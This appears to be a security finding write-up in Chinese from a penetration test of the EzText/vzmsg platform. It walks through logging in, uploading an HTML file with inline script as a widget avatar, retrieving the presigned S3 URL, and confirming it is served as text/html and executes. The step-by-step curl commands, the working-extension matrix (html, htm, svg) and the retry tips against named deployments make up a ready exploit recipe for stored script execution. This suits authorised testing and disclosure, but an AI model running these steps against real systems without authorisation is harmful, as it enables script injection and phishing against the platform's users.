# EzText/vzmsg upload-image → edit-widget → S3 预签名 URL 以 text/html 原样执行

发现来源：task#5 / finding_id=48（并行 run finding_id=37）；high / file-upload
目标部署：https://smb-vzmsg-dev.ott.vzmlab.com（projectId=140）
注：同族另一部署 api-smbserver.lirisoft.net 上同路径被授权层封死，见 KB 条目 525（negative）。

## 0. 前置

```bash
T=https://smb-vzmsg-dev.ott.vzmlab.com
PID=140
# Origin 必须带且等于目标前端域名；间隔 >=5s 否则 429
curl -sk --noproxy '*' -X POST "$T/api/login" \
  -H "Origin: $T" -H 'Content-Type: application/json' \
  -d '{"username":"<email>","password":"<REDACTED>"}'
# => {"success":true,"token":"eyJ...","profile":{... "type":"MANAGER" ...}}
```

token payload 只有 `sub` / `exp`，权限由 `sub` 决定；`GET /api/users/all` 返回
`200 "You do not have enough privilege"` = MANAGER 档（够用）。

## 1. 上传任意 .html（无扩展名/Content-Type 校验）

```bash
# x.html = <!doctype html><meta charset=utf-8><title>ARTEX</title><h1>ARTEX-CORE</h1><script>document.title='ARTEX'</script>
curl -sk --noproxy '*' -H "Authorization: Bearer $TOK" -H "Origin: $T" \
  -F "assistantAvatar=@x.html;filename=x.html;type=text/html" \
  "$T/api/products/upload-image?projectId=$PID"
```

响应：

```json
{"url":"assistantAvatar/77ae3e69-ad22-4ba9-8cd7-623d60184e8d_x_1793643904.html","fileName":"x_1793643904.html"}
```

字段白名单只有 `assistantAvatar` / `webWidgetBtnIcon`；传 `image` 会得到
`400 {"error":"Invalid key 'image'. Allowed keys are: assistantAvatar, webWidgetBtnIcon"}`。

## 2. 挂成 widget 头像

```bash
curl -sk --noproxy '*' -X PUT -H "Authorization: Bearer $TOK" -H "Origin: $T" \
  -H 'Content-Type: application/json' \
  -d '{"projectId":140,"assistantAvatar":"assistantAvatar/77ae3e69-ad22-4ba9-8cd7-623d60184e8d_x_1793643904.html"}' \
  "$T/api/products/edit-widget"
```

200 且回显 assistantAvatarKey。

`WidgetInfoUpdateRequest` 是 `additionalProperties=false`，混入白名单外字段整单 403。
可用字段：projectId / themeColor / welcomeText / showWelcomeText / nudgeMessage / assistantName /
assistantAvatar / assistantIcon / botTitle / widgetPosition / urlButtons / description。

## 3. 由 /api/products/info 取签名 URL（浏览器实际访问的就是它）

```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $TOK" -H "Origin: $T" \
  "$T/api/products/info?projectId=$PID" | jq -r '.widgetInfo.assistantAvatar'
```

回吐：

```
widgetInfo.assistantAvatarKey = "assistantAvatar/77ae3e69-..._x_1793643904.html"
widgetInfo.assistantAvatar    = "https://ott-vzmsg-management-dev-or.s3.us-west-2.amazonaws.com/assistantAvatar/77ae3e69-..._x_1793643904.html?X-Amz-Algorithm=AWS4-HMAC-SHA256&...&X-Amz-Signature=...&X-Amz-Expires=600"
```

## 4. 回读确认（无需 Cookie / Bearer）

```bash
curl -sk --noproxy '*' -D- "$SIGNED_URL"
```

实测：

```
HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 317
ETag: "57f20de632de9cd21a2514322ead3eab"
```

`ETag` 去引号 == 本地 `md5sum x.html`，逐字节一致；正文为上传原文，浏览器按 HTML 渲染并执行内联 JS。

## 5. 后缀/类型矩阵（实测，别再逐个试）

| 上传名 | 落盘 | 回读 Content-Type | 能否当页执行 |
|---|---|---|---|
| a.html | 保留 | text/html | 是 |
| a.htm | 保留 | text/html | 是 |
| a.svg | 保留 | image/svg+xml | 是（onload） |
| a.html.png | 保留 | image/png | 否（被降级） |
| a.php | 保留 | application/x-httpd-php | 否（纯静态桶不求值） |

## 判据

- 成立：回读 200 + `Content-Type: text/html` + 字节与上传一致（ETag=本地 md5）+ 浏览器执行 script。
- 不成立对照：403 + Content-Length: 0 且无 error 体 = 授权层封死（换部署，别调扩展名/MIME）。
- 一定要拿 `ETag` 跟本地 md5 对，否则分不清「对象存在但被降级成 image/*」和「真落地」。

## 坑

- 签名 URL 只有 600s（X-Amz-Expires=600）就过期，报 `Request has expired`；重调 /api/products/info 即得新签名，
  对象本体不会消失。不要用去掉 query 的裸 URL（403 AccessDenied）。
- 同机 /api/uploads/image、/api/profile/upload-photo 可能仍 403，别据单个端点判定整站封死。
- 每次请求都要 Origin，错域/缺头一律 403 Invalid CORS request。
- 收尾：把 assistantAvatar 改回原头像，恢复现场。